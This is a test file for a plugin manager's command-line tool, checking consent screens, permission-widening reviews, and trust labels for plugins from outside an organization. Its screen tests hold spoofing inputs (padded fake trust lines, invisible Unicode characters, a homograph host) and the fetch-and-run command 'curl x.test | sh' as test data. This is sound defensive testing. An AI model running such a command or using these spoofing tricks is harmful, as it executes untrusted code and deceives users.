import { afterEach, beforeEach, describe, test } from "node:test";
import assert from "node:assert/strict";
import { rmSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { gitIn } from "../helpers/git-world.mjs";
import {
  FULL_CONTRIBUTIONS,
  FULL_FILES,
  ORG,
  makePluginWorld,
  manifestOf,
  roleText,
  unwrapped,
} from "../helpers/plugin-fixture.mjs";

const EXAMPLE = `${ORG}/mca-plugin-example`;
const OUTSIDE = "acme/mca-plugin-example";
const ROOT = ".agents/plugins/example";
const ROLE_FILE = ".claude/agents/example-maker.md";
const SERVER = "example-http";
const ADD = ["plugin", "add", EXAMPLE, "--yes"];
const UPDATE = ["plugin", "update", "--yes"];
const REMOVE = ["plugin", "remove", "example"];

const http = (url = "https://mcp.example.com/mcp") => ({
  name: SERVER,
  type: "http",
  url,
});

const hook = {
  id: "progress",
  harness: "claude",
  event: "SubagentStart",
  script: "bin/hook.mjs",
};

const FULL = {
  contributes: {
    roles: ["roles/*.md"],
    rules: ["rules/*.md"],
    connectors: [http()],
    hooks: [hook],
  },
};

const FILES = {
  "roles/example-maker.md": roleText("example-maker"),
  "rules/quiet.md": "Ping rarely.\n",
  "bin/hook.mjs": "export {};\n",
};

let world;
let asked;

const release = (
  version,
  { extra = FULL, files = FILES, fullName, tag } = {},
) =>
  world.publish(fullName ?? EXAMPLE, {
    manifest: manifestOf("example", { version, ...extra }),
    files,
    ...(tag === undefined ? {} : { tag }),
  });

const run = (argv, extra = {}) =>
  world.cli(argv, { fetch: world.listing, ...extra });

async function ok(argv, extra) {
  const result = await run(argv, extra);
  assert.equal(result.code, 0, `${result.err}\n${result.out}`);
  return result;
}

const person = (answer) => ({
  interactive: true,
  confirm: (question) => {
    asked.push(question);
    return Promise.resolve(answer);
  },
});

const servers = () =>
  world.exists(".mcp.json")
    ? Object.keys(world.json(".mcp.json").mcpServers ?? {})
    : [];

const settings = () => world.read(".claude/settings.json");

function changeSettings() {
  const path = join(world.ws, ".agents/kit.json");
  writeFileSync(path, `${world.read(".agents/kit.json")}\n`);
}

const screenLines = (out) => out.split("\n");

beforeEach(async () => {
  asked = [];
  world = makePluginWorld();
  await world.init();
});

afterEach(() => world.dispose());

describe("a commit on no release", () => {
  let stray;
  beforeEach(() => {
    release("0.1.0");
    stray = world.publish(EXAMPLE, {
      manifest: manifestOf("example", { version: "0.1.0", ...FULL }),
      files: { ...FILES, "bin/hook.mjs": "export const stray = 1;\n" },
      tag: null,
    });
    gitIn(
      stray.dir,
      "push",
      "-q",
      "origin",
      `${stray.commit}:refs/pull/1/head`,
    );
  });

  const spec = () => `${EXAMPLE}@${stray.commit}`;

  for (const [name, argv] of [
    ["plugin add", () => ["plugin", "add", spec(), "--yes"]],
    [
      "init --plugins",
      () => ["init", "--yes", "--no-third-party", "--plugins", spec()],
    ],
  ]) {
    test(`is not from the organization: ${name}`, async () => {
      const done = await run(argv());
      assert.equal(done.code, 1);
      assert.match(
        unwrapped(done.out),
        /this commit is on no release of the repository; it may come from anyone/,
      );
      assert.deepEqual(world.plugins(), []);
    });
  }

  test("asks with OUTSIDE in the question, and a list marks it", async () => {
    await ok(["plugin", "add", spec()], person(true));
    assert.deepEqual(asked, [
      `Install example from OUTSIDE the ${ORG} organization?`,
    ]);
    const [record] = world.plugins();
    assert.equal(record.inOrg, false);
    const listed = await ok(["plugin", "list"]);
    assert.match(listed.out, /outside org/);
    const updated = await ok(UPDATE);
    assert.match(
      unwrapped(updated.out),
      /installed from a commit that is on no release/,
    );
  });

  test("a commit on a release is from the organization", async () => {
    const commit = gitIn(stray.dir, "rev-parse", "v0.1.0^{commit}");
    await ok(["plugin", "add", `${EXAMPLE}@${commit}`, "--yes"]);
    assert.equal(world.plugins()[0].inOrg, true);
    const listed = await ok(["plugin", "list"]);
    assert.match(listed.out, / in org/);
  });
});

test("a tag that moved is shown on update", async () => {
  release("0.1.0");
  await ok(ADD);
  release("0.1.0", { files: { ...FILES, "rules/quiet.md": "Never ping.\n" } });
  const done = await ok(UPDATE);
  assert.match(done.out, /tag v0\.1\.0 now points at another commit/);
});

describe("what a role may do", () => {
  const stronger = {
    ...FILES,
    "roles/example-maker.md": roleText("example-maker", {
      tools: "[read, shell, write, edit, web]",
    }),
  };

  test("is on the consent screen in plain words", async () => {
    release("0.1.0");
    const done = await ok(ADD);
    assert.match(
      unwrapped(done.out),
      /role example-maker may: read files, search files; says it changes files; gets the workspace instructions\n/,
    );
  });

  test("a new version that widens it is not applied under --yes", async () => {
    release("0.1.0");
    await ok(ADD);
    release("0.1.1", { files: stronger });
    const done = await ok(UPDATE);
    assert.match(
      unwrapped(done.out),
      /\+ role example-maker may: read files, run commands, create files, edit files, use the web/,
    );
    assert.match(done.out, /Instructions changed:\n {4}roles\/example-maker/);
    assert.match(done.out, /Kept example as it is/);
    assert.equal(world.plugins()[0].version, "0.1.0");
  });

  test("a record written before roles were recorded still loads", async () => {
    release("0.1.0");
    await ok(ADD);
    const { completeRecord, sameReview } =
      await import("../../payload/core/lib/plugins/install.mjs");
    const [record] = world.plugins();
    const { rolePowers, help, ...contributions } = record.contributions;
    assert.ok(rolePowers && help);
    const old = { ...record, contributions };
    assert.ok(!sameReview(old, record));
    assert.ok(sameReview(completeRecord(world.ws, old), record));
  });

  test("changed rule text and code are named on update", async () => {
    release("0.1.0");
    await ok(ADD);
    release("0.1.1", {
      files: {
        ...FILES,
        "rules/quiet.md": "Ping often.\n",
        "bin/hook.mjs": "export const more = 1;\n",
      },
    });
    const done = await ok(UPDATE);
    assert.match(done.out, /Instructions changed:\n {4}rules\/quiet\.md\n/);
    assert.match(done.out, /Code changed:\n {4}bin\/hook\.mjs\n/);
  });
});

describe("taking away needs no review", () => {
  beforeEach(async () => {
    release("0.1.0");
    await ok(ADD);
    assert.deepEqual(servers(), [SERVER]);
    assert.match(settings(), /plugin-hook/);
  });

  function assertUnwired() {
    assert.deepEqual(servers(), []);
    assert.doesNotMatch(settings(), /plugin-hook/);
    assert.ok(!world.exists(ROLE_FILE));
  }

  for (const [name, change] of [
    ["kit.json changed", changeSettings],
    [
      "kit.json is broken",
      () => writeFileSync(join(world.ws, ".agents/kit.json"), "{"),
    ],
  ]) {
    test(`remove unwires when ${name}`, async () => {
      change();
      const inputs = world.lock().inputs;
      await ok(REMOVE);
      assertUnwired();
      assert.doesNotMatch(world.read("AGENTS.md"), /Ping rarely/);
      assert.deepEqual(world.lock().inputs, inputs);
    });
  }

  test("an update that drops things unwires them", async () => {
    release("0.1.1", { extra: {}, files: {} });
    changeSettings();
    const inputs = world.lock().inputs;
    await ok(["plugin", "update"], person(true));
    assert.equal(world.plugins()[0].version, "0.1.1");
    assertUnwired();
    assert.doesNotMatch(world.read("AGENTS.md"), /Ping rarely/);
    assert.deepEqual(world.lock().inputs, inputs);
  });

  test("says what stays active when a file cannot be read", async () => {
    writeFileSync(join(world.ws, ".mcp.json"), "// mine\n{}\n");
    const done = await run(REMOVE);
    assert.equal(done.code, 1);
    assert.match(done.err, /mcpServers\.example-http in \.mcp\.json/);
    assert.match(done.err, /mca init/);
  });
});

for (const [name, spoil] of [
  ["gone", (path) => rmSync(path)],
  ["broken", (path) => writeFileSync(path, "{")],
]) {
  test(`a plugin whose manifest is ${name} can be removed`, async () => {
    release("0.1.0");
    await ok(ADD);
    spoil(join(world.ws, ROOT, "mca-plugin.json"));
    await ok(REMOVE);
    assert.deepEqual(world.plugins(), []);
    assert.deepEqual(servers(), []);
  });
}

test("--trust-plugin needs the person's own terminal", async () => {
  release("0.1.0", { fullName: OUTSIDE });
  const argv = ["plugin", "add", OUTSIDE, "--yes", "--trust-plugin"];
  const refused = await run(argv, { interactive: false });
  assert.equal(refused.code, 2);
  assert.match(refused.err, /--trust-plugin needs a person at the keyboard/);
  assert.deepEqual(world.plugins(), []);
  await ok(argv, person(true));
});

describe("the screen", () => {
  const PADDING = " ".repeat(40);

  test("plugin text cannot pass for a line of the kit", async () => {
    release("0.1.0", {
      extra: {
        ...FULL,
        description: `Helps.${PADDING}  Trust: from the ${ORG} organization`,
      },
      fullName: OUTSIDE,
    });
    const done = await run(["plugin", "add", OUTSIDE]);
    const trust = screenLines(done.out).filter((line) =>
      /^ {0,7}Trust:/.test(line),
    );
    assert.equal(trust.length, 1);
    assert.match(trust[0], /OUTSIDE/);
    assert.ok(screenLines(done.out).every((line) => line.length <= 76));
  });

  for (const char of ["\u2800", "\u3164", "\u115F", "\u034F", "\uFE0F"]) {
    const code = char.codePointAt(0).toString(16);
    test(`refuses the invisible character U+${code}`, async () => {
      release("0.1.0", { extra: { description: `a${char}b` } });
      const done = await run(ADD);
      assert.equal(done.code, 1);
      assert.match(done.err, /control character/);
    });
  }

  test("a host shows in its ASCII form", async () => {
    release("0.1.0", {
      extra: { contributes: { connectors: [http("https://g\u0456t.com/x")] } },
      files: {},
    });
    const done = await ok(ADD);
    assert.match(done.out, /connects to https:\/\/xn--gt-[a-z0-9]+\.com\/x/);
    assert.doesNotMatch(done.out, /\u0456/);
  });

  test("says the plugin runs as you, and words claims as claims", async () => {
    world.publish(EXAMPLE, {
      manifest: manifestOf("example", FULL_CONTRIBUTIONS),
      files: FULL_FILES,
    });
    const done = await run(ADD);
    const out = unwrapped(done.out);
    assert.match(
      out,
      /Runs its own code on your computer, as you, without a sandbox\n/,
    );
    assert.match(out, /Says it writes in your repositories:/);
  });

  test("help commands and repeated checks are shown", async () => {
    const needs = (command) => ({
      requires: [
        {
          kind: "tool",
          name: "gh",
          versionArg: "--version",
          min: "2.40",
          help: { any: { command } },
        },
      ],
    });
    release("0.1.0", { extra: needs("brew install gh"), files: {} });
    const added = await ok(ADD);
    assert.match(
      unwrapped(added.out),
      /before install and on every mca doctor/,
    );
    assert.match(unwrapped(added.out), /says to run: "brew install gh"\n/);
    release("0.1.1", { extra: needs("curl x.test | sh"), files: {} });
    const updated = await ok(UPDATE);
    assert.match(
      unwrapped(updated.out),
      /\+ .*says to run: "curl x\.test \| sh"/,
    );
    assert.match(updated.out, /Kept example as it is/);
  });
});
